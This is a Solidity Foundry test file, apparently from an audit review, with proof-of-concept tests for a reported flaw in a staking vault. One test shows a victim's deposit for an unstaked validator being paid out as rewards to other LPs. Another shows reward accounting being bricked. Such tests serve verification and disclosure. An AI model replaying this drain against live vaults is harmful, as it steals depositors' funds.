pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import { StakingFundsVault } from "../../contracts/liquid-staking/StakingFundsVault.sol";
import { LPToken } from "../../contracts/liquid-staking/LPToken.sol";
import {
    TestUtils,
    MockLiquidStakingManager,
    MockAccountManager
} from "../utils/TestUtils.sol";

contract ReviewASFVTest is TestUtils {

    StakingFundsVault vault;
    address victim = address(0xBEEF);
    address lpOfMintedKnot = accountTwo;

    function setUp() public {
        factory = createMockLSDNFactory();
        manager = deployDefaultLiquidStakingNetwork(factory, admin);
        vault = manager.stakingFundsVault();

        // knot four: fully funded, staked and derivatives minted -> vault totalShares = 4 ether
        registerSingleBLSPubKey(accountTwo, blsPubKeyFour, accountFive);
        vm.deal(lpOfMintedKnot, 4 ether);
        vm.prank(lpOfMintedKnot);
        vault.depositETHForStaking{value: 4 ether}(blsPubKeyFour, 4 ether);
        vm.deal(address(this), 24 ether);
        manager.savETHVault().depositETHForStaking{value: 24 ether}(blsPubKeyFour, 24 ether);
        stakeAndMintDerivativesSingleKey(blsPubKeyFour);
        assertEq(vault.totalShares(), 4 ether);
        assertEq(address(vault).balance, 0);
    }

    /// claim A-06: a deposit for a not-yet-staked knot is counted as rewards for minted-knot LPs, who can claim it
    function test_A06_depositForOtherKnotStolenAsRewards() public {
        // second knot registered by another node runner; victim funds it
        registerSingleBLSPubKey(accountOne, blsPubKeyTwo, accountThree);
        vm.deal(victim, 4 ether);
        vm.prank(victim);
        vault.depositETHForStaking{value: 4 ether}(blsPubKeyTwo, 4 ether);

        vm.warp(block.timestamp + 3 hours);

        // LP of minted knot claims "rewards" that are actually the victim's principal
        uint256 before = lpOfMintedKnot.balance;
        vm.prank(lpOfMintedKnot);
        vault.claimRewards(lpOfMintedKnot, getBytesArrayFromBytes(blsPubKeyFour));
        assertEq(lpOfMintedKnot.balance - before, 4 ether, "victim deposit paid out as rewards");
        assertEq(address(vault).balance, 0);

        // victim cannot get the unstaked ETH back
        vm.prank(victim);
        vm.expectRevert(bytes("Transfer failed"));
        vault.burnLPTokensForETHByBLS(getBytesArrayFromBytes(blsPubKeyTwo), getUint256ArrayFromValues(4 ether));
    }

    /// claim A-06 (second effect): after the second knot stakes, balance < totalETHSeen and every reward update underflows
    function test_A06b_stakingSecondKnotBricksRewardAccounting() public {
        registerSingleBLSPubKey(accountOne, blsPubKeyTwo, accountThree);
        vm.deal(victim, 4 ether);
        vm.prank(victim);
        vault.depositETHForStaking{value: 4 ether}(blsPubKeyTwo, 4 ether);
        assertEq(vault.totalETHSeen(), 4 ether, "deposit was recorded as seen rewards");

        vm.deal(address(this), 24 ether);
        manager.savETHVault().depositETHForStaking{value: 24 ether}(blsPubKeyTwo, 24 ether);
        stakeSingleBlsPubKey(blsPubKeyTwo); // manager pulls the 4 ETH to the smart wallet
        assertEq(address(vault).balance, 0);

        // real rewards of 1 ETH arrive; all reward paths now revert on underflow
        vm.deal(address(this), 1 ether);
        (bool ok,) = address(vault).call{value: 1 ether}("");
        assertTrue(ok);
        vm.warp(block.timestamp + 3 hours);
        vm.expectRevert();
        vault.updateAccumulatedETHPerLP();
        vm.prank(lpOfMintedKnot);
        vm.expectRevert();
        vault.claimRewards(lpOfMintedKnot, getBytesArrayFromBytes(blsPubKeyFour));
    }
}
